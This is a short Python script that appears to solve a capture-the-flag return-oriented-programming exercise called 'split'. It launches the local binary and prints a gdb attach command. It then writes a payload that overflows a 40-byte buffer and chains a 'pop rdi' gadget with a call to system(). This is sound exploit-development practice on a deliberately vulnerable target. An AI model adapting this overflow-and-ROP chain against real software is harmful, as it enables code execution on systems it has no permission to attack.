import subprocess

proc = subprocess.Popen(['./split'], stdin=subprocess.PIPE, stdout=subprocess.PIPE)
print(proc.stdout.read1().decode())

print(f'sudo gdb ./split --ex \'attach {proc.pid}\' --ex \'b *0x400741\' --ex \'layout asm\' --ex \'layout regs\'')
input("t:")

# pop rdi, ret (0x601060)
# system call
payload = b'A' * 40 + (0x4007c3).to_bytes(length=8, byteorder='little')
payload += (0x601060).to_bytes(length=8, byteorder='little')
payload += (0x40074b).to_bytes(length=8, byteorder='little')

proc.stdin.write(payload)

proc.stdin.flush()

for line in proc.stdout:
    print(line.decode())

status = proc.wait()
proc.stdin.close()

print(status)

